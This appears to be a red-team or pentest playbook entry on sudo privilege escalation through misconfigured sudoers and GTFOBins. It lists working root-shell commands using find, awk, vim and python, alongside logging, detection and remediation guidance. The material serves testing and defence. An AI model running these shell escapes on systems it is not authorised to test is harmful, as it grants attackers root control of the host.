---
id: PE-SUDO-GTFOBINS
title: "Sudo Privilege Abuse via Misconfigured sudoers / GTFOBins"
category: privilege-escalation
attack: ["T1548.003"]
platforms: ["linux", "macos"]
tags: ["sudo", "sudoers", "gtfobins", "nopasswd", "misconfiguration"]
tools: ["sudo", "linpeas"]
risk: high
---
# Sudo Privilege Abuse via Misconfigured sudoers / GTFOBins

> **ATT&CK:** T1548.003 · **Category:** Privilege Escalation · **Platforms:** linux, macos · **OPSEC risk:** high

## Overview

Sudo lets designated users run specific commands as root. Overly broad sudoers rules - NOPASSWD entries, wildcards, or entries permitting binaries that can spawn a shell, read/write arbitrary files, or execute code - let a low-privileged user escalate to root. GTFOBins catalogues how common binaries (vi, less, awk, find, tar, python, etc.) can be abused when runnable via sudo. Checking sudo rights is a standard first step on any Linux host.

## Commands

```bash
# List the commands the current user may run via sudo; flag NOPASSWD entries and any permitted binary that appears on GTFOBins.
sudo -l
# If 'find' is sudo-permitted, -exec launches a root shell (canonical GTFOBins technique).
sudo find . -exec /bin/sh \; -quit
# Root shell when awk/gawk is sudo-permitted.
sudo awk 'BEGIN{system("/bin/sh")}'
# Shell escape when an editor/pager (vim, less, man) is sudo-permitted; many can run subprocesses as root (also try :set shell / :shell).
sudo vim -c ':!/bin/sh'
# If an interpreter is sudo-permitted, call setuid(0) then spawn a shell.
sudo python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
```

## Detection & OPSEC

Every sudo invocation is logged to the auth/authpriv facility (/var/log/auth.log, /var/log/secure, or journald) with the real user, target user and the exact command, e.g. 'USER=root ; COMMAND=/usr/bin/find ...' - a sudo-permitted binary immediately spawning /bin/sh or /bin/bash is a strong IOC, and 'sudo -l' itself is logged. auditd execve records the child shell with anomalous parentage (find/awk/vim -> root shell). Enabling I/O logging (log_input/log_output in sudoers) captures the full session. Moderately loud: sudo is centrally logged on well-managed hosts, so abuse is readily visible in a SIEM.

## Remediation

Grant sudo narrowly: avoid NOPASSWD and wildcards, never permit shell-escapable binaries (editors, pagers, interpreters, find, tar, etc.) unless unavoidable, and use the sudoers NOEXEC tag and command digests to constrain execution. Audit sudoers with 'visudo -c' and tooling such as Lynis, cross-referencing permitted binaries against GTFOBins. Keep sudo patched - e.g. CVE-2021-3156 ('Baron Samedit' heap overflow) and CVE-2019-14287 (runas -u#-1 bypass) are themselves root escalations. Centralise sudo logging and alert on sudo-run binaries spawning shells.

## References

- https://attack.mitre.org/techniques/T1548/003/
- https://gtfobins.github.io/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html

